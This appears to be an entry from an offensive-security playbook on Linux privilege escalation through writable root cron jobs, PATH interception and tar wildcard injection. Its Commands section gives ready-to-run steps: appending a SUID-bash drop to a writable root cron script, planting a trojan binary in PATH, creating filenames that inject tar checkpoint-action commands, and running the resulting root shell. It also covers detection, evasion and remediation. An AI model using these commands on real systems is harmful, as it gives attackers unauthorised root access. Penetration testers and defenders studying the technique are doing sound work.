---
id: PE-CRON-PATH-HIJACK
title: "Writable Cron Jobs & PATH Interception"
category: privilege-escalation
attack: ["T1053.003", "T1574.007"]
platforms: ["linux"]
tags: ["cron", "pspy", "path", "wildcard"]
tools: ["pspy", "cron"]
risk: medium
---
# Writable Cron Jobs & PATH Interception

> **ATT&CK:** T1053.003, T1574.007 · **Category:** Privilege Escalation · **Platforms:** linux · **OPSEC risk:** medium

## Overview

Root-owned cron jobs that execute world-writable scripts, call binaries by relative name, run with a writable PATH entry, or use unquoted wildcards can be hijacked to run attacker code as root. Because cron runs on a schedule, this is typically combined with pspy to observe jobs you cannot read. PATH interception applies equally to any root-run script that invokes a command without an absolute path.

## Commands

```bash
# Review system cron jobs, the PATH they set, and script permissions.
cat /etc/crontab; ls -la /etc/cron.d/ /etc/cron.daily/ /etc/cron.hourly/ 2>/dev/null
# Passively watch processes/cron without root to catch scheduled jobs and the binaries they call.
./pspy64 -pf -i 1000
# Append to a world-writable root cron script so it drops a SUID bash on next run.
echo 'cp /bin/bash /tmp/rootbash; chmod +s /tmp/rootbash' >> <WRITABLE_ROOT_SCRIPT>
# If a root job calls <CALLED_BIN> by relative name with a writable PATH entry first, plant a trojan earlier in PATH.
printf '#!/bin/sh\ncp /bin/bash /tmp/rb; chmod +s /tmp/rb\n' > /tmp/<CALLED_BIN>; chmod +x /tmp/<CALLED_BIN>; export PATH=/tmp:$PATH
# Wildcard injection: if a root cron runs 'tar *' in a writable dir, these filenames become tar checkpoint options.
touch ./--checkpoint=1 "./--checkpoint-action=exec=sh <SCRIPT>"
# Execute the SUID shell the hijacked job dropped.
/tmp/rootbash -p
```

## Detection & OPSEC

pspy is passive (it only reads /proc) and leaves no logs. Cron execution itself is logged by cron/syslog (CRON (pam_unix) and job lines in /var/log/syslog or /var/log/cron), so an unexpected binary or modified script run by root is visible. Editing a script changes its mtime/ctime, which file-integrity monitoring (FIM) catches. The SUID-bash drop and a root process spawning sh from a cron context are strong EDR/auditd signals.

## Remediation

Ensure cron scripts and their parent directories are root-owned and not group/world-writable; audit with find for writable files referenced by cron. Use absolute paths for every binary in cron jobs and scripts, and set an explicit, minimal PATH at the top of crontab. Avoid unquoted shell globbing on untrusted directories (use ./ or -- end-of-options). Deploy FIM on /etc/cron*, cron spool and job scripts, and alert on mtime changes and anomalous root child processes.

## References

- https://attack.mitre.org/techniques/T1053/003/
- https://attack.mitre.org/techniques/T1574/007/
- https://github.com/DominicBreuker/pspy

